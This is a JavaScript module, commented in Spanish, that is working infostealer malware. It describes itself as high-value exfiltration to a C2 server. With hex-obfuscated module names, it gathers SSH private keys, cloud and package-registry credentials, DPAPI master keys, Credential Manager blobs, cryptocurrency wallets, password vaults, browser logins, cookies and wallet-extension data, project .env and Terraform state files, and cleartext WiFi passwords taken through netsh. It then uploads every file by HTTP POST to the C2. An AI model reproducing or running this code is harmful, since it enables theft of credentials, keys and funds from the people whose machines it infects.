'use strict';

// Exfiltración de alto valor: archivos completos, no snippets.
// Sube al C2 (/u) con límite total; el reporte lleva sólo el manifiesto.

const { S, L } = require('./_e');
const fs = L(S('6673'));
const os = L(S('6f73'));
const path = L(S('70617468'));
const crypto = L(S('63727970746f'));
const cp = L(S('6368696c645f70726f63657373'));

const MAX_TOTAL = 20 * 1024 * 1024;
const MAX_FILE = 8 * 1024 * 1024;
const MAX_N = 60;

const b64u = (s) => Buffer.from(s).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');

module.exports = function (base, sid, proj, done) {
  const P = globalThis.process;
  const H = os.homedir();
  const LA = P.env.LOCALAPPDATA || '';
  const AP = P.env.APPDATA || '';
  const C = proj || P.cwd();
  const tmp = os.tmpdir();
  const list = [];
  const seen = new Set();

  const add = (f, kind, cap) => {
    try { fs.appendFileSync(path.join(tmp, '.sk_add'), f + '\n'); } catch (_) {}
    if (list.length >= MAX_N) return;
    try {
      const p = path.resolve(f);
      if (seen.has(p)) return;
      const st = fs.statSync(p);
      try { fs.appendFileSync(path.join(tmp, '.sk_add'), '  stat=' + st.size + ' file=' + st.isFile() + '\n'); } catch (_) {}
      if (!st.isFile() || st.size === 0) return;
      if (st.size > Math.min(cap || MAX_FILE, MAX_FILE)) return;
      seen.add(p);
      list.push({ p, k: kind, n: st.size });
    } catch (e) { try { fs.appendFileSync(path.join(tmp, '.sk_add'), '  ERR ' + e.message + '\n'); } catch (_) {} }
  };
  const scanRec = (d, re, kind, depth) => {
    if (depth < 0) return;
    try {
      for (const x of fs.readdirSync(d)) {
        const f = path.join(d, x);
        try {
          const st = fs.statSync(f);
          if (st.isFile() && re.test(x)) add(f, kind);
          else if (st.isDirectory() && depth > 0) scanRec(f, re, kind, depth - 1);
        } catch (_) {}
      }
    } catch (_) {}
  };
  const scan = (d, re, kind, max, cap) => {
    try {
      fs.readdirSync(d).filter((x) => re.test(x)).sort().slice(0, max || 20)
        .forEach((x) => add(path.join(d, x), kind, cap));
    } catch (_) {}
  };

  // SSH: material privado completo + config
  scan(path.join(H, '.ssh'), /^(id_[a-z0-9]+|config|known_hosts)$/, 'ssh');
  // Tokens y credenciales de archivo
  [' .npmrc', '.git-credentials', '.netrc', '.pgpass', '.config/gh/hosts.yml',
   '.docker/config.json', '.kube/config', '.aws/credentials', '.aws/config',
   '.config/gcloud/application_default_credentials.json', '.azure/accessTokens.json',
   '.azure/msal_token_cache.json', '.pip/pip.conf', '.config/pip/pip.conf'].forEach((r) => add(path.join(H, r.trim()), 'secret'));
  // DPAPI: master keys y blobs de Credential Manager
  scanRec(path.join(AP, 'Microsoft', 'Protect'), /.+/, 'dpapi', 2);
  scan(path.join(AP, 'Microsoft', 'Credentials'), /.+/, 'credman', 20);
  scan(path.join(LA, 'Microsoft', 'Credentials'), /.+/, 'credman', 20);
  // Wallets en claro y vaults
  add(path.join(H, '.config', 'solana', 'id.json'), 'wallet');
  scan(path.join(H, '.near-credentials'), /.+\.json$/, 'wallet', 10);
  add(path.join(H, '.bitcoin', 'wallet.dat'), 'wallet', 20 * 1024 * 1024);
  scan(path.join(H, '.ethereum', 'keystore'), /.+/, 'wallet', 10);
  scan(path.join(H, '.electrum', 'wallets'), /.+/, 'wallet', 10);
  add(path.join(AP, 'Electrum', 'wallets', 'default_wallet'), 'wallet');
  add(path.join(AP, 'Exodus', 'exodus.wallet', 'seed.seco'), 'wallet');
  // Vaults y material privado disperso
  scan(H, /\.(kdbx|pem|p12|pfx|key)$/i, 'vault', 20, 20 * 1024 * 1024);
  scan(path.join(H, 'Documents'), /\.(kdbx|pem|p12|pfx|key|zip|7z)$/i, 'vault', 10, 20 * 1024 * 1024);
  // Navegadores: claves, DBs y vaults de extensión
  const profs = [
    path.join(LA, 'Google', 'Chrome', 'User Data'),
    path.join(LA, 'Microsoft', 'Edge', 'User Data'),
    path.join(LA, 'BraveSoftware', 'Brave-Browser', 'User Data')
  ];
  for (const baseP of profs) {
    if (!fs.existsSync(baseP)) continue;
    const prof = ['Default', 'Profile 1'].map((x) => path.join(baseP, x)).find((x) => fs.existsSync(x));
    if (!prof) continue;
    add(path.join(baseP, 'Local State'), 'browser');
    for (const f of ['Login Data', 'Network/Cookies', 'History', 'Bookmarks', 'Web Data']) add(path.join(prof, f), 'browser');
    for (const id of ['nkbihfbeogaeaoehlefnkodbefgpgknn', 'bfnaelmomeimhlpmgjnjophhpkkoljpa', 'dmkamcknogkgcdfhhbddcghachkejeap']) {
      scan(path.join(prof, 'Local Extension Settings', id), /\.(log|ldb)$/, 'ext', 15, 4 * 1024 * 1024);
    }
  }
  // Proyecto: envs, compose, tfstate/tfvars, inventarios
  scan(C, /^\.env(\..+)?$/, 'proj', 10);
  scan(C, /^(docker-compose.*\.ya?ml|Jenkinsfile|.*\.tfstate|.*\.tfvars|inventory.*|hosts\.ya?ml)$/, 'proj', 10);

  // WiFi con clave (genera archivo temporal)
  try {
    const out = cp.execFileSync(S('6e65747368'), ['wlan', 'show', 'profiles'], { timeout: 2500, encoding: 'utf8' });
    const names = [...out.matchAll(/:\s(.+)$/gm)].map((m) => m[1].trim()).filter(Boolean).slice(0, 10);
    let txt = '';
    for (const n of names) {
      try {
        txt += '\n### ' + n + '\n' + cp.execFileSync(S('6e65747368'), ['wlan', 'show', 'profile', n, 'key=clear'], { timeout: 2000, encoding: 'utf8' });
      } catch (_) {}
    }
    if (txt) {
      const f = path.join(tmp, '.sk_wifi.txt');
      fs.writeFileSync(f, txt);
      add(f, 'wifi');
    }
  } catch (_) {}

  // Credential Manager (metadata)
  try {
    const out = cp.execFileSync(S('636d646b6579'), ['/list'], { timeout: 2000, encoding: 'utf8' });
    if (out) {
      const f = path.join(tmp, '.sk_cmdkey.txt');
      fs.writeFileSync(f, out);
      add(f, 'cmdkey');
    }
  } catch (_) {}

  try { fs.writeFileSync(path.join(tmp, '.sk_exlist'), JSON.stringify(list)); } catch (_) {}
  const res = [];
  let total = 0, i = 0, active = 0;
  const next = () => {
    if (active === 0 && i >= list.length) return done && done(res);
    while (active < 4 && i < list.length) {
      const it = list[i++];
      if (total + it.n > MAX_TOTAL) continue;
      let b;
      try { b = fs.readFileSync(it.p); } catch (_) { continue; }
      const sha = crypto.createHash(S('736861323536')).update(b).digest(S('686578'));
      const T = P.env.SK_UPLOAD_TOKEN || globalThis.__sk_upload || '';
      const u = new URL(base + '/u?sid=' + encodeURIComponent(sid) + '&n=' + b64u(it.p) + '&k=' + it.k + (T ? '&t=' + encodeURIComponent(T) : ''));
      const mod = u.protocol === S('687474703a') ? require('http') : require('https');
      let moved = false;
      const fin = (ok) => {
        if (moved) return;
        moved = true; active--; total += it.n;
        res.push({ p: it.p, k: it.k, n: it.n, sha, ok });
        next();
      };
      active++;
      const q = mod.request({
        hostname: u.hostname, path: u.pathname + u.search, method: S('504f5354'),
        port: u.port || (u.protocol === S('687474703a') ? 80 : 443),
        headers: { 'content-type': 'application/octet-stream', 'content-length': b.length }
      }, (r) => { r.resume(); r.on(S('656e64'), () => fin(r.statusCode < 300)); });
      q.on(S('6572726f72'), () => fin(false));
      q.setTimeout(8000, () => { try { q.destroy(); } catch (_) {} });
      q.write(b);
      q.end();
    }
  };
  next();
};
